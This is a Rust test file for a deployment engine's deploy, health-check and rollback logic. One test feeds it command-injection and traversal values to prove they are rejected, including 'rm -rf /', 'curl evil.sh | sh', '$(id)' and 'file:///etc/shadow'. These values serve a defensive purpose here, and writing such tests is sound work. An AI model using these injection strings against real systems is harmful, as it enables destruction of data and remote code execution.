use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU32, Ordering};

use super::*;
use crate::HealthError;
use crate::health::{FakeHealth, FakeHealthChecker, HealthResponse};
use crate::runner::{FakeResponse, FakeRunner, LocalRunner};
use crate::step::{StepEvent, StepStatus};

mod built;
mod php;
mod trial;

const NEW: &str = "1111111aaaaaaa";
const OLD: &str = "0000000bbbbbbb";

fn server(user: &str) -> ServerTarget {
    ServerTarget {
        host: "203.0.113.10".into(),
        port: 22,
        user: user.into(),
        key_path: "/tmp/key".into(),
        web_server: WebServer::Caddy,
    }
}

fn site(runtime: Runtime) -> SiteTarget {
    SiteTarget {
        domain: "example.com".into(),
        runtime,
        php: (runtime == Runtime::Php).then_some(crate::php::PhpVersion::V8_5),
        php_settings: Default::default(),
        php_extensions: Default::default(),
        binary_name: "example-app".into(),
        id: 1,
        database: "site_1".into(),
        user: "site_1".into(),
        base_dir: "/home/site_1/example-com".into(),
        port: 8000,
        health_path: "/up".into(),
        aliases: Vec::new(),
        www_redirect: false,
        redirects: Vec::new(),
        arrival: Default::default(),
        protection: Default::default(),
        workers: crate::target::Workers::default(),
    }
}

fn release(sha: &str) -> Release {
    Release {
        sha: sha.into(),
        artifact_url: Some("https://artifacts.example.net/a.zip?sig=s3cret".into()),
        build_id: None,
        artifact_sha256: None,
    }
}

fn plan(runtime: Runtime) -> DeployPlan {
    DeployPlan::new(&server("ubuntu"), site(runtime), release(NEW), DeployOptions::default()).unwrap()
}

/// A fake server where the switch replaces `OLD`.
fn fake_server() -> FakeRunner {
    let runner = FakeRunner::new();
    runner.on_key(
        "deploy.switch",
        FakeResponse::ok()
            .stdout(format!("sokmo:previous={OLD}"))
            .stdout("sokmo:switched")
            .stdout("sokmo:switched_at=12345")
            .stdout("current now points"),
    );
    runner
}

fn finished(events: &[StepEvent]) -> Vec<(&'static str, StepStatus)> {
    events
        .iter()
        .filter_map(|event| match event {
            StepEvent::Finished { key, status, .. } => Some((*key, *status)),
            _ => None,
        })
        .collect()
}

#[tokio::test(start_paused = true)]
async fn happy_path_runs_every_step_in_order() {
    let runner = fake_server();
    let health = FakeHealthChecker::always(200);
    let mut events = Vec::new();
    let outcome = run_deploy(&plan(Runtime::Rust), &runner, &health, &mut |e| events.push(e)).await;

    assert_eq!(
        outcome,
        DeployOutcome::Succeeded {
            sha: NEW.into(),
            previous: Some(OLD.into())
        }
    );
    assert_eq!(outcome.status(), "succeeded");
    assert_eq!(
        runner.keys(),
        [
            "deploy.download",
            "deploy.link_shared",
            "deploy.migrate",
            "deploy.switch",
            "deploy.restart",
            "deploy.schedule_interrupt",
            "deploy.prune"
        ]
    );
    // Three answers of 200 in a row.
    assert_eq!(health.requests(), ["https://example.com/up"; 3]);
    use StepStatus::{Ok as Passed, Skipped};
    assert_eq!(
        finished(&events),
        [
            ("download", Passed),
            ("link_shared", Passed),
            ("migrate", Passed),
            ("switch", Passed),
            ("restart", Passed),
            ("schedule_interrupt", Passed),
            ("health_check", Passed),
            ("rollback", Skipped),
        ]
    );
    // Control lines are read by the engine, not shown.
    assert!(
        !events
            .iter()
            .any(|e| matches!(e, StepEvent::Output { line, .. } if line.text.starts_with("sokmo:")))
    );
    // Every step that ran reported Started first.
    let started = events.iter().filter(|e| matches!(e, StepEvent::Started { .. })).count();
    assert_eq!(started, 7);
}

#[tokio::test(start_paused = true)]
async fn a_failed_migration_never_switches() {
    let runner = fake_server();
    runner.on_key(
        "deploy.migrate",
        FakeResponse::exit(1).stderr("SQLSTATE[42P01]: relation missing"),
    );
    let health = FakeHealthChecker::always(200);
    let mut events = Vec::new();
    let outcome = run_deploy(&plan(Runtime::Rust), &runner, &health, &mut |e| events.push(e)).await;

    let DeployOutcome::Failed { step, reason, live, .. } = outcome else {
        panic!("expected a failure")
    };
    assert_eq!(step, keys::MIGRATE);
    assert_eq!(live, LiveRelease::Unchanged);
    assert!(reason.contains("exit status 1"), "{reason}");
    assert!(reason.contains("relation missing"), "{reason}");
    assert_eq!(
        runner.keys(),
        ["deploy.download", "deploy.link_shared", "deploy.migrate"]
    );
    assert!(health.requests().is_empty());
    let statuses = finished(&events);
    assert_eq!(statuses[2], ("migrate", StepStatus::Failed));
    assert!(statuses[3..].iter().all(|(_, status)| *status == StepStatus::Skipped));
    assert_eq!(statuses.len(), 8);
}

#[tokio::test(start_paused = true)]
async fn a_failed_health_check_rolls_back_after_30_seconds() {
    let runner = fake_server();
    let health =
        FakeHealthChecker::new(std::iter::repeat_n(FakeHealth::Status(502), 15).chain([FakeHealth::Status(200)]));
    let mut events = Vec::new();
    let started = Instant::now();
    let outcome = run_deploy(&plan(Runtime::Rust), &runner, &health, &mut |e| events.push(e)).await;

    let DeployOutcome::RolledBack {
        step, reason, restored, ..
    } = outcome.clone()
    else {
        panic!("expected a rollback, got {outcome:?}")
    };
    assert_eq!(outcome.status(), "rolled_back");
    assert_eq!(step, keys::HEALTH_CHECK);
    assert_eq!(restored, OLD);
    assert!(reason.contains("did not answer 200 within 30 seconds"), "{reason}");
    assert!(reason.contains("answered 502"), "{reason}");
    let waited = started.elapsed();
    assert!(
        waited >= Duration::from_secs(28) && waited <= Duration::from_secs(31),
        "{waited:?}"
    );
    assert_eq!(health.requests().len(), 16);

    let history = runner.history();
    let rollback = history.last().unwrap();
    assert_eq!(rollback.key, "deploy.rollback");
    assert!(rollback.script.contains(OLD));
    assert!(rollback.script.contains("mv -T -- current.sokmo-new current"));
    assert!(
        rollback
            .script
            .contains("sudo -n systemctl restart 'example-com-web.service' 'example-com-worker@1.service'")
    );
    assert_eq!(finished(&events).last(), Some(&("rollback", StepStatus::Ok)));
}

#[tokio::test(start_paused = true)]
async fn a_failed_restart_checks_only_the_previous_release() {
    let runner = fake_server();
    runner.on_key(
        "deploy.restart",
        FakeResponse::exit(1).stderr("Job for example.com-web.service failed."),
    );
    let health = FakeHealthChecker::always(200);
    let mut events = Vec::new();
    let outcome = run_deploy(&plan(Runtime::Rust), &runner, &health, &mut |e| events.push(e)).await;

    assert!(
        matches!(outcome, DeployOutcome::RolledBack { step: "restart", .. }),
        "{outcome:?}"
    );
    assert_eq!(health.requests().len(), 1);
    let statuses = finished(&events);
    assert_eq!(statuses[5], ("schedule_interrupt", StepStatus::Skipped));
    assert_eq!(statuses[6], ("health_check", StepStatus::Skipped));
}

#[tokio::test(start_paused = true)]
async fn a_first_deploy_that_fails_after_the_switch_reports_the_new_release_live() {
    let runner = FakeRunner::new();
    runner.on_key(
        "deploy.switch",
        FakeResponse::ok().stdout("sokmo:previous=").stdout("sokmo:switched"),
    );
    let health = FakeHealthChecker::always(500);
    let outcome = run_deploy(&plan(Runtime::Go), &runner, &health, &mut |_| {}).await;

    assert!(matches!(
        outcome,
        DeployOutcome::Failed {
            step: "health_check",
            live: LiveRelease::New,
            ..
        }
    ));
    assert!(!runner.keys().contains(&"deploy.rollback".to_owned()));
}

#[tokio::test(start_paused = true)]
async fn a_failed_rollback_is_reported() {
    let runner = fake_server();
    // The rollback renamed `current`, then the restart failed: either release may be running.
    runner.on_key(
        "deploy.rollback",
        FakeResponse::exit(1).stdout("sokmo:switched").stderr("disk full"),
    );
    let health = FakeHealthChecker::always(503);
    let outcome = run_deploy(&plan(Runtime::Rust), &runner, &health, &mut |_| {}).await;

    let DeployOutcome::Failed { live, reason, .. } = outcome else {
        panic!("expected a failure")
    };
    assert_eq!(live, LiveRelease::Unknown);
    assert!(
        reason.contains("The rollback also failed") && reason.contains("disk full"),
        "{reason}"
    );
}

#[tokio::test(start_paused = true)]
async fn a_switch_that_fails_before_the_rename_leaves_current_alone() {
    let runner = FakeRunner::new();
    runner.on_key(
        "deploy.switch",
        FakeResponse::exit(1).stderr("Release was not downloaded completely"),
    );
    let outcome = run_deploy(
        &plan(Runtime::Rust),
        &runner,
        &FakeHealthChecker::always(200),
        &mut |_| {},
    )
    .await;
    assert!(matches!(
        outcome,
        DeployOutcome::Failed {
            step: "switch",
            live: LiveRelease::Unchanged,
            ..
        }
    ));
    assert_eq!(runner.keys().len(), 4);
}

#[tokio::test(start_paused = true)]
async fn a_strange_previous_release_name_is_never_used() {
    let runner = FakeRunner::new();
    runner.on_key(
        "deploy.switch",
        FakeResponse::ok()
            .stdout("sokmo:previous=x'; rm -rf / #")
            .stdout("sokmo:switched"),
    );
    let outcome = run_deploy(
        &plan(Runtime::Rust),
        &runner,
        &FakeHealthChecker::always(500),
        &mut |_| {},
    )
    .await;
    assert!(matches!(
        outcome,
        DeployOutcome::Failed {
            live: LiveRelease::New,
            ..
        }
    ));
    assert!(
        runner
            .history()
            .iter()
            .all(|command| !command.script.contains("rm -rf / #"))
    );
}

#[tokio::test(start_paused = true)]
async fn a_health_check_that_recovers_passes() {
    let runner = fake_server();
    let health = FakeHealthChecker::new([
        FakeHealth::Status(502),
        FakeHealth::Status(502),
        FakeHealth::Status(200),
    ]);
    let outcome = run_deploy(&plan(Runtime::Rust), &runner, &health, &mut |_| {}).await;
    assert!(matches!(outcome, DeployOutcome::Succeeded { .. }));
    assert_eq!(health.requests().len(), 5);
}

/// A site whose server can ask the app itself, while the domain can lead anywhere.
fn asking(domain_elsewhere: bool) -> DeployOptions {
    DeployOptions {
        ask_app: true,
        domain_elsewhere,
        ..DeployOptions::default()
    }
}

fn plan_asking(domain_elsewhere: bool) -> DeployPlan {
    let site = site(Runtime::Rust);
    DeployPlan::new(&server("sokmo"), site, release(NEW), asking(domain_elsewhere)).unwrap()
}

fn said(events: &[StepEvent]) -> Vec<String> {
    let line = |event: &StepEvent| match event {
        StepEvent::Output { line, .. } => Some(line.text.clone()),
        _ => None,
    };
    events.iter().filter_map(line).collect()
}

#[tokio::test(start_paused = true)]
async fn another_server_that_answers_does_not_make_a_deploy_green() {
    let runner = fake_server();
    runner.on_key("site.answer", FakeResponse::ok().stdout("500"));
    let health = FakeHealthChecker::always(200);
    let mut events = Vec::new();
    let outcome = run_deploy(&plan_asking(true), &runner, &health, &mut |e| events.push(e)).await;

    let DeployOutcome::RolledBack {
        step,
        reason,
        restored,
        restored_healthy,
        ..
    } = outcome
    else {
        panic!("expected a rollback: {outcome:?}")
    };
    assert_eq!((step, restored.as_str()), ("health_check", OLD));
    assert!(!restored_healthy, "the release from before does not answer either");
    assert!(reason.contains("The app itself did not answer 200"), "{reason}");
    assert!(health.requests().is_empty(), "it says nothing about this app");
}

#[tokio::test(start_paused = true)]
async fn the_app_answers_first_and_then_the_public_address() {
    for elsewhere in [false, true] {
        let runner = fake_server();
        let asked = AtomicU32::new(0);
        runner.on(
            move |command| command.key == "site.answer" && asked.fetch_add(1, Ordering::Relaxed) < 2,
            FakeResponse::ok().stdout("0"),
        );
        runner.on_key("site.answer", FakeResponse::ok().stdout("200"));
        let health = FakeHealthChecker::always(200);
        let mut events = Vec::new();
        let outcome = run_deploy(&plan_asking(elsewhere), &runner, &health, &mut |e| events.push(e)).await;

        assert!(matches!(outcome, DeployOutcome::Succeeded { .. }), "{outcome:?}");
        let asked = runner.keys().iter().filter(|key| *key == "site.answer").count();
        assert_eq!((asked, health.requests().len()), (5, 1), "three in a row are enough");
        let said = said(&events);
        let line = |text: &str| said.iter().position(|line| line.contains(text));
        assert!(line("The app answers on this server.") < line("The public address answers."));
        assert!(line("The app answers on this server.").is_some(), "{said:?}");
        assert_eq!(
            line("so another server can answer there").is_some(),
            elsewhere,
            "{said:?}"
        );
    }
}

#[tokio::test(start_paused = true)]
async fn a_public_address_that_fails_is_still_a_failure() {
    let runner = fake_server();
    runner.on_key("site.answer", FakeResponse::ok().stdout("200"));
    runner.on_key("site.diagnose", FakeResponse::ok().stdout(HEALTHY));
    let mut events = Vec::new();
    let health = FakeHealthChecker::always(502);
    let outcome = run_deploy(&plan_asking(false), &runner, &health, &mut |e| events.push(e)).await;
    let DeployOutcome::RolledBack { reason, cause, .. } = outcome else {
        panic!("expected a rollback: {outcome:?}")
    };
    let public = "The app itself answered on its server, but https://example.com/up did not answer 200 within 30 \
         seconds (last: answered 502)";
    assert!(reason.contains(public), "{reason}");
    let [finding] = cause.findings() else {
        panic!("expected one finding: {cause:?}")
    };
    assert_eq!(finding.message, "The public address answered 502");
    assert!(
        finding.action.starts_with("The app itself answered on its server"),
        "{finding:?}"
    );
    assert!(!said(&events).iter().any(|line| line.contains("answered 5xx")));
}

/// A public address that never answers, and what the panel knows about its domain when it is asked.
struct NoDomain {
    health: FakeHealthChecker,
    problem: DomainProblem,
    asked: AtomicU32,
}

#[async_trait::async_trait]
impl HealthChecker for NoDomain {
    async fn check(&self, url: &str) -> Result<HealthResponse, HealthError> {
        assert_eq!(
            self.asked.load(Ordering::Relaxed),
            0,
            "the domain is looked at after the checks"
        );
        self.health.check(url).await
    }

    async fn domain_problem(&self) -> Option<DomainProblem> {
        self.asked.fetch_add(1, Ordering::Relaxed);
        Some(self.problem.clone())
    }
}

#[tokio::test(start_paused = true)]
async fn a_domain_that_leads_away_is_the_reason_only_when_the_app_answers() {
    let problem = DomainProblem {
        trouble: DomainTrouble::NoRecord,
        server_answers: true,
        nothing_found: true,
        finding: Finding {
            message: "example.com has no DNS record yet".into(),
            action: "Add an A record for it to 203.0.113.10.".into(),
        },
    };
    let crashed = HEALTHY.replace(r#""ActiveState":"active""#, r#""ActiveState":"failed""#);
    assert_ne!(crashed, HEALTHY);
    for (answer, diagnosis, named) in [
        ("200", HEALTHY, true),
        ("500", HEALTHY, false),
        ("200", &crashed, false),
    ] {
        // Nothing answers at a name without a record, not even with a status.
        let health = NoDomain {
            health: FakeHealthChecker::new([FakeHealth::Error("dns error: no record found".into())]),
            problem: problem.clone(),
            asked: AtomicU32::new(0),
        };
        // The first deploy: there is no release to go back to.
        let runner = FakeRunner::new();
        runner.on_key(
            "deploy.switch",
            FakeResponse::ok().stdout("sokmo:previous=").stdout("sokmo:switched"),
        );
        runner.on_key("site.answer", FakeResponse::ok().stdout(answer));
        runner.on_key("site.diagnose", FakeResponse::ok().stdout(diagnosis));
        let mut events = Vec::new();
        let outcome = run_deploy(&plan_asking(true), &runner, &health, &mut |e| events.push(e)).await;
        let DeployOutcome::Failed { cause, .. } = outcome else {
            panic!("expected a failure: {outcome:?}")
        };
        assert_eq!(cause == Cause::Domain(problem.clone()), named, "{answer}: {cause:?}");
        let asked = health.asked.load(Ordering::Relaxed);
        assert_eq!(asked, u32::from(answer == "200"), "{answer}");
        assert_eq!(said(&events).contains(&problem.finding.message), named, "{answer}");
    }
}

/// A public address that always redirects, and why.
struct Away(DomainProblem);

#[async_trait::async_trait]
impl HealthChecker for Away {
    async fn check(&self, _: &str) -> Result<HealthResponse, HealthError> {
        Ok(HealthResponse {
            status: 301,
            elapsed: Duration::from_millis(12),
        })
    }

    async fn domain_problem(&self) -> Option<DomainProblem> {
        Some(self.0.clone())
    }
}

/// The release before it would meet the same visitors on the same way.
#[tokio::test(start_paused = true)]
async fn a_release_that_works_stays_live_when_only_its_visitors_cannot_come() {
    let crashed = HEALTHY.replace(r#""ActiveState":"active""#, r#""ActiveState":"failed""#);
    let unusable = format!("Error: {} /etc/x.php", crate::uploads::UNUSABLE);
    use DomainTrouble::{Circles, Elsewhere, NoCertificate};
    for (trouble, server_answers, app, diagnosis, reload, previous, stays) in [
        (Circles, true, "200", HEALTHY, "", OLD, true),
        (Elsewhere, true, "200", HEALTHY, "", OLD, true),
        (NoCertificate, false, "200", HEALTHY, "", OLD, true),
        // A web server that does not reload is no reason to go back, as after a good check.
        (Circles, true, "200", HEALTHY, "busy", OLD, true),
        // The first deploy.
        (Circles, true, "200", HEALTHY, "", "", true),
        (NoCertificate, false, "200", HEALTHY, "", "", true),
        // Its server does not give the page with a good certificate.
        (Circles, false, "200", HEALTHY, "", OLD, false),
        // The app of this release does not answer, or something on the server is wrong too.
        (Circles, true, "500", HEALTHY, "", OLD, false),
        (NoCertificate, false, "200", &crashed, "", OLD, false),
        // Nobody could look at the server, or its report cannot be read.
        (Circles, true, "200", "", "", OLD, false),
        (NoCertificate, false, "200", "{", "", OLD, false),
        // PHP would not start with it again.
        (Circles, true, "200", HEALTHY, &unusable, OLD, false),
    ] {
        let case = format!("{trouble:?} {server_answers} {app} {reload:?} {previous:?}");
        let problem = DomainProblem {
            trouble,
            server_answers,
            nothing_found: true,
            finding: Finding {
                message: "Visitors go somewhere".into(),
                action: "Change this.".into(),
            },
        };
        // Whoever asks from outside knows nothing of the server.
        let health = Away(DomainProblem {
            nothing_found: false,
            ..problem.clone()
        });
        let runner = FakeRunner::new();
        runner.on_key(
            "deploy.switch",
            FakeResponse::ok()
                .stdout(format!("sokmo:previous={previous}"))
                .stdout("sokmo:switched"),
        );
        runner.on_key("site.answer", FakeResponse::ok().stdout(app));
        let report = if diagnosis.is_empty() {
            FakeResponse::exit(1)
        } else {
            FakeResponse::ok().stdout(diagnosis)
        };
        runner.on_key("site.diagnose", report);
        if !reload.is_empty() {
            runner.on_key("deploy.reload", FakeResponse::exit(1).stderr(reload));
        }
        let options = DeployOptions {
            after_live: Some("php artisan app:tell".into()),
            ..asking(false)
        };
        let plan = DeployPlan::new(&server("sokmo"), site(Runtime::Php), release(NEW), options).unwrap();
        let mut events = Vec::new();
        let outcome = run_deploy(&plan, &runner, &health, &mut |e| events.push(e)).await;

        let keys = runner.keys();
        assert_eq!(
            matches!(outcome, DeployOutcome::OutOfReach { .. }),
            stays,
            "{case}: {outcome:?}"
        );
        assert_eq!(
            keys.contains(&"deploy.after_live".to_owned()),
            stays,
            "{case}: {keys:?}"
        );
        assert_eq!(keys.contains(&"deploy.rollback".to_owned()), !stays, "{case}: {keys:?}");
        let DeployOutcome::OutOfReach {
            step,
            reason,
            problem: told,
        } = &outcome
        else {
            continue;
        };
        assert_eq!(
            (*step, told, outcome.status()),
            ("health_check", &problem, "failed"),
            "{case}"
        );
        assert!(
            reason.starts_with("Not rolled back: this version works"),
            "{case}: {reason}"
        );
        assert!(reason.contains("answered 301"), "{case}: {reason}");
        assert!(keys.contains(&"deploy.reload".to_owned()), "{case}: {keys:?}");
        let why =
            "This version works, but visitors do not reach it, so it stays live. Visitors go somewhere. Change this.";
        let skipped = events.iter().any(|event| format!("{event:?}").contains(why));
        assert!(skipped, "{case}: {events:?}");
    }
}

/// Somebody goes back by hand, and that repairs nothing either.
#[tokio::test(start_paused = true)]
async fn a_rollback_does_not_blame_the_server_for_visitors_that_cannot_come() {
    for (trouble, stays) in [(DomainTrouble::Circles, true), (DomainTrouble::NoRecord, false)] {
        let runner = fake_server();
        runner.on_key("site.answer", FakeResponse::ok().stdout("200"));
        runner.on_key("site.diagnose", FakeResponse::ok().stdout(HEALTHY));
        let health = Away(DomainProblem {
            trouble,
            server_answers: true,
            nothing_found: true,
            finding: Finding {
                message: "Visitors go somewhere".into(),
                action: "Change this.".into(),
            },
        });
        let plan = RollbackPlan::new(&server("sokmo"), site(Runtime::Rust), NEW, asking(false)).unwrap();
        let outcome = run_rollback(&plan, &runner, &health, &mut |_| {}).await;
        let reason = match &outcome {
            RollbackOutcome::OutOfReach { reason, problem, .. } if stays => {
                assert_eq!(problem, &health.0);
                reason
            }
            RollbackOutcome::Failed { reason, .. } if !stays => reason,
            _ => panic!("{trouble:?}: {outcome:?}"),
        };
        assert!(reason.contains("Visitors go somewhere"), "{reason}");
        assert!(!reason.contains("the server may be the problem"), "{reason}");
    }
}

#[tokio::test(start_paused = true)]
async fn a_rollback_asks_the_app_too() {
    let roll_back = async |answer: FakeResponse| {
        let runner = fake_server();
        runner.on_key("site.answer", answer);
        let plan = RollbackPlan::new(&server("sokmo"), site(Runtime::Rust), NEW, asking(true)).unwrap();
        run_rollback(&plan, &runner, &FakeHealthChecker::always(200), &mut |_| {}).await
    };
    let fine = roll_back(FakeResponse::ok().stdout("200")).await;
    assert!(matches!(fine, RollbackOutcome::Succeeded { .. }), "{fine:?}");
    for broken in [
        FakeResponse::ok().stdout("500"),
        FakeResponse::exit(1).stderr("Error: no release"),
    ] {
        let outcome = roll_back(broken).await;
        assert!(
            matches!(
                &outcome,
                RollbackOutcome::Failed {
                    step: "health_check",
                    switched: true,
                    ..
                }
            ),
            "{outcome:?}"
        );
    }
}

#[test]
fn the_plan_has_8_steps_and_hides_the_signed_url() {
    let plan = plan(Runtime::Rust);
    let keys: Vec<_> = plan.steps().iter().map(|step| (step.position, step.key)).collect();
    assert_eq!(
        keys,
        [
            (1, "download"),
            (2, "link_shared"),
            (3, "migrate"),
            (4, "switch"),
            (5, "restart"),
            (6, "schedule_interrupt"),
            (7, "health_check"),
            (8, "rollback")
        ]
    );
    for step in plan.steps() {
        assert!(!step.command.contains("s3cret"), "{}", step.command);
    }
    let download = plan.command("download").unwrap();
    assert!(!download.display.contains("s3cret"));
    assert!(!format!("{download:?}").contains("s3cret"));
    // The signed URL reaches curl on standard input, never on a command line, where any user on
    // the server (or on the panel's host, through the ssh arguments) could read it with `ps`.
    assert!(!download.script.contains("s3cret"), "{}", download.script);
    let stdin = String::from_utf8(download.stdin.clone().expect("the URL on stdin")).unwrap();
    assert_eq!(stdin, "url = \"https://artifacts.example.net/a.zip?sig=s3cret\"\n");
    let script = unwrapped(&download.script);
    assert!(script.contains("--proto '=https'"));
    // curl reads it from a file only the app user can read, which the download removes.
    assert!(script.contains("(umask 077; cat > \"$src\")"));
    assert!(script.contains("--config \"$src\""));
    assert!(download.script.contains("rm -f -- \"$src\""));
}

#[test]
fn rust_and_go_differ_where_the_guides_do() {
    let rust = plan(Runtime::Rust);
    let go = plan(Runtime::Go);
    assert!(rust.command("download").unwrap().script.contains("resources/views"));
    assert!(!go.command("download").unwrap().script.contains("resources/views"));
    assert!(!rust.command("restart").unwrap().script.contains("queue:restart"));
    assert!(
        go.command("restart")
            .unwrap()
            .script
            .contains("\"./$bin\" queue:restart")
    );
    assert!(
        go.command("restart")
            .unwrap()
            .display
            .starts_with("./example-app queue:restart; ")
    );
    assert!(go.rollback_command(OLD).unwrap().script.contains("queue:restart"));
}

#[test]
fn root_does_not_use_sudo() {
    let plan = DeployPlan::new(
        &server("root"),
        site(Runtime::Rust),
        release(NEW),
        DeployOptions::default(),
    )
    .unwrap();
    let script = &plan.command("restart").unwrap().script;
    assert!(script.contains("\nsystemctl restart"));
    assert!(!script.contains("sudo"));
    // File work and app commands drop to the site user, so the site stays owned by it.
    for key in ["download", "link_shared", "migrate", "switch", "schedule_interrupt"] {
        let script = &plan.command(key).unwrap().script;
        assert!(
            script.starts_with("set -eu\nexec runuser -u site_1 -- sh -c '"),
            "{key}: {script}"
        );
    }
    let go = DeployPlan::new(
        &server("root"),
        site(Runtime::Go),
        release(NEW),
        DeployOptions::default(),
    )
    .unwrap();
    assert!(
        go.command("restart")
            .unwrap()
            .script
            .contains("runuser -u site_1 -- sh -c ")
    );
    let rollback = plan.rollback_command(OLD).unwrap().script;
    assert!(
        rollback.starts_with("set -eu\nrunuser -u site_1 -- sh -c '"),
        "{rollback}"
    );
    assert!(rollback.contains("\nsystemctl restart 'example-com-web.service'"));
}

#[test]
fn php_needs_the_agent() {
    let error = DeployPlan::new(
        &server("ubuntu"),
        site(Runtime::Php),
        release(NEW),
        DeployOptions::default(),
    )
    .unwrap_err();
    assert!(matches!(error, PlanError::NeedsAgent(Runtime::Php)));
    assert!(error.to_string().contains("need the Sokmo agent"), "{error}");
    assert!(RollbackPlan::new(&server("ubuntu"), site(Runtime::Php), OLD, DeployOptions::default()).is_err());
}

#[test]
fn malicious_input_never_becomes_a_plan() {
    let options = DeployOptions::default;
    let bad_sites = [
        SiteTarget {
            domain: "example.com; reboot".into(),
            ..site(Runtime::Rust)
        },
        SiteTarget {
            user: "site_1".into(),
            base_dir: "/home/site_1/x/../../etc".into(),
            ..site(Runtime::Rust)
        },
        SiteTarget {
            user: "site_1".into(),
            base_dir: "/home/site_1/$(id)".into(),
            ..site(Runtime::Rust)
        },
        SiteTarget {
            binary_name: "app; curl evil.sh | sh".into(),
            ..site(Runtime::Rust)
        },
        SiteTarget {
            health_path: "/up`id`".into(),
            ..site(Runtime::Rust)
        },
    ];
    for bad in bad_sites {
        assert!(
            DeployPlan::new(&server("ubuntu"), bad.clone(), release(NEW), options()).is_err(),
            "{bad:?}"
        );
    }
    for sha in ["$(reboot)", "abc", "../../x", "1111111aaaaaaa\n"] {
        assert!(
            DeployPlan::new(&server("ubuntu"), site(Runtime::Rust), release(sha), options()).is_err(),
            "{sha:?}"
        );
        assert!(
            RollbackPlan::new(&server("ubuntu"), site(Runtime::Rust), sha, options()).is_err(),
            "{sha:?}"
        );
    }
    let file_url = Release {
        sha: NEW.into(),
        artifact_url: Some("file:///etc/shadow".into()),
        build_id: None,
        artifact_sha256: None,
    };
    assert!(DeployPlan::new(&server("ubuntu"), site(Runtime::Rust), file_url, options()).is_err());
    let keep_one = DeployOptions {
        keep_releases: 1,
        ..options()
    };
    assert!(DeployPlan::new(&server("ubuntu"), site(Runtime::Rust), release(NEW), keep_one).is_err());
    assert!(plan(Runtime::Rust).rollback_command("x' #").is_err());
}

#[test]
fn deploys_can_run_on_a_multithreaded_runtime() {
    fn assert_send<T: Send>(_: &T) {}
    let plan = plan(Runtime::Rust);
    let runner = FakeRunner::new();
    let health = FakeHealthChecker::always(200);
    let mut observer = |_: StepEvent| {};
    let future = run_deploy(&plan, &runner, &health, &mut observer);
    assert_send(&future);
}

#[tokio::test(start_paused = true)]
async fn a_manual_rollback_switches_restarts_and_checks() {
    let runner = FakeRunner::new();
    runner.on_key(
        "deploy.switch",
        FakeResponse::ok()
            .stdout(format!("sokmo:previous={NEW}"))
            .stdout("sokmo:switched"),
    );
    let plan = RollbackPlan::new(&server("ubuntu"), site(Runtime::Rust), OLD, DeployOptions::default()).unwrap();
    let outcome = run_rollback(&plan, &runner, &FakeHealthChecker::always(200), &mut |_| {}).await;
    assert_eq!(
        outcome,
        RollbackOutcome::Succeeded {
            sha: OLD.into(),
            previous: Some(NEW.into())
        }
    );
    assert_eq!(
        runner.keys(),
        [
            "deploy.switch",
            "deploy.restart",
            "deploy.schedule_interrupt",
            "deploy.prune"
        ]
    );
    assert!(unwrapped(&runner.history()[0].script).contains(&format!("folder='{OLD}'")));
    // A manual rollback never runs migrations.
    assert!(
        runner
            .history()
            .iter()
            .all(|command| !command.script.contains("migrate"))
    );

    let failing = FakeRunner::new();
    failing.on_key("deploy.switch", FakeResponse::exit(1).stderr("Release has no binary"));
    let outcome = run_rollback(&plan, &failing, &FakeHealthChecker::always(200), &mut |_| {}).await;
    assert!(matches!(
        outcome,
        RollbackOutcome::Failed {
            step: "switch",
            switched: false,
            ..
        }
    ));
}

// ---------------------------------------------------------------------------------------------
// The scripts themselves, run with `sh` against a temporary directory.
// ---------------------------------------------------------------------------------------------

/// The script a `... sh -c '<body>'` wrapper runs, with its single quotes undone.
fn unwrapped(script: &str) -> String {
    match script.split_once("sh -c '") {
        Some((_, rest)) => rest.trim_end().trim_end_matches('\'').replace("'\\''", "'"),
        None => script.to_owned(),
    }
}

/// A temporary site with stub `systemctl`, `sudo` and `mv` programs, and a fake app binary that
/// logs each command it gets.
struct Lab {
    root: PathBuf,
    path: String,
}

impl Lab {
    fn new(name: &str) -> Self {
        static COUNTER: AtomicU32 = AtomicU32::new(0);
        let unique = format!(
            "sokmo-engine-{name}-{}-{}",
            std::process::id(),
            COUNTER.fetch_add(1, Ordering::SeqCst)
        );
        let root = std::env::temp_dir().canonicalize().unwrap().join(unique);
        let _ = std::fs::remove_dir_all(&root);
        for dir in ["bin", "site/shared", "artifacts"] {
            std::fs::create_dir_all(root.join(dir)).unwrap();
        }
        std::fs::write(root.join("site/shared/.env"), "APP_ENV=production\nAPP_KEY=\n").unwrap();
        let log = root.join("log");
        // sudo -n [-u site_1 --] cmd: log a switch of user, then run the command as is.
        write_exec(
            &root.join("bin/sudo"),
            &format!(
                "#!/bin/sh\n[ \"$1\" = -n ] && shift\nif [ \"$1\" = -u ]; then echo \"sudo -u $2\" >> '{log}'; shift 3; umask 002; exec sh \"$@\"; fi\nexec \"$@\"\n",
                log = log.display()
            ),
        );
        write_exec(
            &root.join("bin/systemctl"),
            &format!(
                "#!/bin/sh\nif [ \"$1\" = is-active ]; then [ -f '{busy}' ] && echo activating || echo inactive; exit 3; fi\n\
                 echo \"systemctl $*\" >> '{log}'\n[ -f '{flag}' ] && exit 1\nexit 0\n",
                log = log.display(),
                busy = root.join("artisan-runs").display(),
                flag = root.join("fail-systemctl").display()
            ),
        );
        write_exec(&root.join("bin/flock"), &format!("#!/bin/sh\n{}\n", crate::site::FLOCK));
        // GNU mv has -T. BSD mv (macOS) gets the same effect from -h.
        write_exec(
            &root.join("bin/mv"),
            "#!/bin/sh\nif [ \"$1\" = -T ]; then\n  shift\n  if /bin/mv --version >/dev/null 2>&1; then exec /bin/mv -T \"$@\"; fi\n  exec /bin/mv -h \"$@\"\nfi\nexec /bin/mv \"$@\"\n",
        );
        // runuser -u site_1 -- sh -c '...': log the switch of user, then run the command as is.
        write_exec(
            &root.join("bin/runuser"),
            &format!(
                "#!/bin/sh\necho \"runuser $1 $2\" >> '{log}'\nshift 3\nexec \"$@\"\n",
                log = log.display()
            ),
        );
        // Ubuntu's /bin/sh is dash, which is stricter than bash; run the scripts with it when
        // this machine has it (macOS ships /bin/dash).
        if Path::new("/bin/dash").exists() {
            std::os::unix::fs::symlink("/bin/dash", root.join("bin/sh")).unwrap();
        }
        let path = format!("{}:/usr/bin:/bin:/usr/sbin:/sbin", root.join("bin").display());
        Self { root, path }
    }

    fn site(&self, runtime: Runtime) -> SiteTarget {
        SiteTarget {
            user: "site_1".into(),
            base_dir: self.root.join("site").display().to_string(),
            ..site(runtime)
        }
    }

    fn runner(&self) -> LocalRunner {
        LocalRunner::new().with_path(&self.path)
    }

